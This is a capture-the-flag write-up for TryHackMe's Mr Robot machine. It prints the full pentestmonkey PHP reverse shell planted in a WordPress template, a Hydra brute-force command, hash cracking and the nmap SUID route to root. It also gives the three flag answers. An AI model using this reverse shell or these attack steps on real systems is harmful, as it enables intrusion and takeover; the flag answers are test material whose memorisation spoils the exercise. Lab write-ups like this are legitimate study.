
Mr Robot styled machine from TryHackMe. There are 3 hidden keys located on the machine.
Let's start with nmap scan.
`nmap -A -v -T4 -p- 10.112.156.108`

Results:
```
22/tcp  open   ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 2f:1a:9d:02:d6:c7:21:c0:27:66:26:fb:62:32:f7:1e (RSA)
|   256 9f:c6:15:cf:be:50:f8:0d:aa:a0:9b:d3:6c:01:aa:a5 (ECDSA)
|_  256 ff:1d:b1:d6:57:b2:c5:29:98:c0:98:f0:a4:a9:89:ea (ED25519)
80/tcp  closed http
443/tcp closed https
Device type: general purpose|storage-misc
```

I couldn't believe that there was no webapp, so I checked it anyway, and there was interactive website where I could enter commands. Behind those commands were some images and videos from tv series.
I fuzzed the webapp with dirb first, and there were some interesting finds:
```
---- Scanning URL: http://10.112.156.108/ ----
==> DIRECTORY: http://10.112.156.108/0/        
==> DIRECTORY: http://10.112.156.108/admin/    
+ http://10.112.156.108/atom (CODE:301|SIZE:0) 
==> DIRECTORY: http://10.112.156.108/audio/    
==> DIRECTORY: http://10.112.156.108/blog/     
==> DIRECTORY: http://10.112.156.108/css/      
+ http://10.112.156.108/dashboard (CODE:302|SIZE:0)                              
+ http://10.112.156.108/favicon.ico (CODE:200|SIZE:0)                              
==> DIRECTORY: http://10.112.156.108/feed/     
==> DIRECTORY: http://10.112.156.108/image/    
==> DIRECTORY: http://10.112.156.108/Image/    
==> DIRECTORY: http://10.112.156.108/images/   
+ http://10.112.156.108/index.html (CODE:200|SIZE:1104)                           
+ http://10.112.156.108/index.php (CODE:301|SIZE:0)                              
+ http://10.112.156.108/intro (CODE:200|SIZE:516314)                         
==> DIRECTORY: http://10.112.156.108/js/       
+ http://10.112.156.108/license (CODE:200|SIZE:309)                            
+ http://10.112.156.108/login (CODE:302|SIZE:0)                              
+ http://10.112.156.108/page1 (CODE:301|SIZE:0)                              
+ http://10.112.156.108/phpmyadmin (CODE:403|SIZE:94)                             
+ http://10.112.156.108/rdf (CODE:301|SIZE:0)  
+ http://10.112.156.108/readme (CODE:200|SIZE:64)                             
+ http://10.112.156.108/robots (CODE:200|SIZE:41)                             
+ http://10.112.156.108/robots.txt (CODE:200|SIZE:41)                             
+ http://10.112.156.108/rss (CODE:301|SIZE:0)  
+ http://10.112.156.108/rss2 (CODE:301|SIZE:0) 
+ http://10.112.156.108/sitemap (CODE:200|SIZE:0)                              
+ http://10.112.156.108/sitemap.xml (CODE:200|SIZE:0)                              
==> DIRECTORY: http://10.112.156.108/video/    
==> DIRECTORY: http://10.112.156.108/wp-admin/ 
+ http://10.112.156.108/wp-config (CODE:200|SIZE:0)                              
==> DIRECTORY: http://10.112.156.108/wp-content/                                       
+ http://10.112.156.108/wp-cron (CODE:200|SIZE:0)                              
==> DIRECTORY: http://10.112.156.108/wp-includes/                                      
+ http://10.112.156.108/wp-links-opml (CODE:200|SIZE:227)                            
+ http://10.112.156.108/wp-load (CODE:200|SIZE:0)                              
+ http://10.112.156.108/wp-login (CODE:200|SIZE:2620)                           
+ http://10.112.156.108/wp-mail (CODE:500|SIZE:3074)                           
+ http://10.112.156.108/wp-settings (CODE:500|SIZE:0)                              
+ http://10.112.156.108/wp-signup (CODE:302|SIZE:0)                              
+ http://10.112.156.108/xmlrpc (CODE:405|SIZE:42)                             
+ http://10.112.156.108/xmlrpc.php (CODE:405|SIZE:42)                             
---- Entering directory: http://10.112.156.108/0/ ----
+ http://10.112.156.108/0/atom (CODE:301|SIZE:0)                              
==> DIRECTORY: http://10.112.156.108/0/feed/   
+ http://10.112.156.108/0/index.php (CODE:301|SIZE:0)                             
+ http://10.112.156.108/0/rdf (CODE:301|SIZE:0)                              
+ http://10.112.156.108/0/rss (CODE:301|SIZE:0)                              
+ http://10.112.156.108/0/rss2 (CODE:301|SIZE:0)                              
---- Entering directory: http://10.112.156.108/admin/ ----
+ http://10.112.156.108/admin/atom (CODE:301|SIZE:0)                              
==> DIRECTORY: http://10.112.156.108/admin/audio/             
==> DIRECTORY: http://10.112.156.108/admin/css/               
==> DIRECTORY: http://10.112.156.108/admin/feed/              
==> DIRECTORY: http://10.112.156.108/admin/images/            
+ http://10.112.156.108/admin/index (CODE:200|SIZE:1104)                           
+ http://10.112.156.108/admin/index.html (CODE:200|SIZE:1188)                           
+ http://10.112.156.108/admin/index.php (CODE:301|SIZE:0)                              
+ http://10.112.156.108/admin/intro (CODE:200|SIZE:516314)                         
==> DIRECTORY: http://10.112.156.108/admin/js/ 
+ http://10.112.156.108/admin/rdf (CODE:301|SIZE:0)                              
+ http://10.112.156.108/admin/robot (CODE:200|SIZE:20182320)                       
+ http://10.112.156.108/admin/robots (CODE:200|SIZE:43)                             
+ http://10.112.156.108/admin/robots.txt (CODE:200|SIZE:43)                             
+ http://10.112.156.108/admin/rss (CODE:301|SIZE:0)                              
+ http://10.112.156.108/admin/rss2 (CODE:301|SIZE:0)                              
```

I interrupted fuzzing, because I thought that this should be enough.

I checked `robots.txt` straight away. And found two files:
`key-1-of-3.txt`- where first key was, and `fsocity.dic` - custom dictionary, worth downloading.

**What is key 1?**
**Answer: 073403c8a58a1f80d943455fb30724b9**

I checked dictionary file also, and it was very big - 858160 lines.
From fuzzing I found `/wp-login.php` - login page for wordpress, so I decided to brute force my way in into CMS with dictionary, I found earlier.
For username I decided to start with `Elliot` because he is main character of tv show.
`hydra -l Elliot -P fsocity.dic 10.112.156.108 http-post-form "/wp-login.php:log=^USER^&pwd=^PWD^:incorrect." -t 30`

The password for `Elliot:ER28-0652`. I logged into wordpress and I noticed that user had access to *Editor*, where I can edit templates. I took `404.php` file and changed it content to `php-reverse-shell` from pentestmonkey.

```
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP
// Copyright (C) 2007 pentestmonkey@pentestmonkey.net
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  The author accepts no liability
// for damage caused by this tool.  If these terms are not acceptable to you, then
// do not use this tool.
//
// In all other respects the GPL version 2 applies:
//
// This program is free software; you can redistribute it and/or modify
// it under the terms of the GNU General Public License version 2 as
// published by the Free Software Foundation.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License along
// with this program; if not, write to the Free Software Foundation, Inc.,
// 51 Franklin Street, Fifth Floor, Boston, MA 02110-1301 USA.
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  If these terms are not acceptable to
// you, then do not use this tool.
//
// You are encouraged to send comments, improvements or suggestions to
// me at pentestmonkey@pentestmonkey.net
//
// Description
// -----------
// This script will make an outbound TCP connection to a hardcoded IP and port.
// The recipient will be given a shell running as the current user (apache normally).
//
// Limitations
// -----------
// proc_open and stream_set_blocking require PHP version 4.3+, or 5+
// Use of stream_select() on file descriptors returned by proc_open() will fail and return FALSE under Windows.
// Some compile-time options are needed for daemonisation (like pcntl, posix).  These are rarely available.
//
// Usage
// -----
// See http://pentestmonkey.net/tools/php-reverse-shell if you get stuck.

set_time_limit (0);
$VERSION = "1.0";
$ip = '192.168.138.2';  // CHANGE THIS
$port = 4444;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

//
// Daemonise ourself if possible to avoid zombies later
//

// pcntl_fork is hardly ever available, but will allow us to daemonise
// our php process and avoid zombies.  Worth a try...
if (function_exists('pcntl_fork')) {
	// Fork and have the parent process exit
	$pid = pcntl_fork();
	
	if ($pid == -1) {
		printit("ERROR: Can't fork");
		exit(1);
	}
	
	if ($pid) {
		exit(0);  // Parent exits
	}

	// Make the current process a session leader
	// Will only succeed if we forked
	if (posix_setsid() == -1) {
		printit("Error: Can't setsid()");
		exit(1);
	}

	$daemon = 1;
} else {
	printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

// Change to a safe directory
chdir("/");

// Remove any umask we inherited
umask(0);

//
// Do the reverse shell...
//

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
	printit("$errstr ($errno)");
	exit(1);
}

// Spawn shell process
$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
	printit("ERROR: Can't spawn shell");
	exit(1);
}

// Set everything to non-blocking
// Reason: Occsionally reads will block, even though stream_select tells us they won't
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
	// Check for end of TCP connection
	if (feof($sock)) {
		printit("ERROR: Shell connection terminated");
		break;
	}

	// Check for end of STDOUT
	if (feof($pipes[1])) {
		printit("ERROR: Shell process terminated");
		break;
	}

	// Wait until a command is end down $sock, or some
	// command output is available on STDOUT or STDERR
	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	// If we can read from the TCP socket, send
	// data to process's STDIN
	if (in_array($sock, $read_a)) {
		if ($debug) printit("SOCK READ");
		$input = fread($sock, $chunk_size);
		if ($debug) printit("SOCK: $input");
		fwrite($pipes[0], $input);
	}

	// If we can read from the process's STDOUT
	// send data down tcp connection
	if (in_array($pipes[1], $read_a)) {
		if ($debug) printit("STDOUT READ");
		$input = fread($pipes[1], $chunk_size);
		if ($debug) printit("STDOUT: $input");
		fwrite($sock, $input);
	}

	// If we can read from the process's STDERR
	// send data down tcp connection
	if (in_array($pipes[2], $read_a)) {
		if ($debug) printit("STDERR READ");
		$input = fread($pipes[2], $chunk_size);
		if ($debug) printit("STDERR: $input");
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

// Like print, but does nothing if we've daemonised ourself
// (I can't figure out how to redirect STDOUT like a proper daemon)
function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}

?> 
```

And I set up netcat listener on port 4444.
`nc -lvnp 4444`
And I tried to visit something non-existent on a page.
I got shell as `daemon`. I upgraded it with python: `python3 -c 'import pty;pty.spawn("/bin/bash")'`.
The second key was in the `/home/robot` directory but I couldn't read it. There was also `password.raw-md5` file which I could read.
`robot:c3fcd3d76192e4007dfb496cca67e13b`

So, I used hashcat to crack it.
First with earlier found dictionary, but without results, and then I used `rockyou.txt` and cracked hash.
Plaintext password was: `abcdefghijklmnopqrstuvwxyz`.
Next, I ssh'ed into the machine as `robot` user and grab second key.

**What is key 2?**
**Answer: 822c73956184f694993bede3eb39f959**

From there, I checked for files with `s` bit set - SUID.
`find / -type f -perm -04000 -ls 2>/dev/null`

And there it was: `4430     20 -rwsr-xr-x   1 root     root        17272 Jun  2  2025 /usr/local/bin/nmap`

I checked gtfobins for an exploit. And I found one, that can elevate privileges and land shell as `root`.
First type: `nmap --interactive`
And then: `!sh`

I got shell as `root`. In the `/root` directory there was a third flag.

**What is key 3?**
**Answer: 04787ddef27c3dee1ee161b21670b4e4**

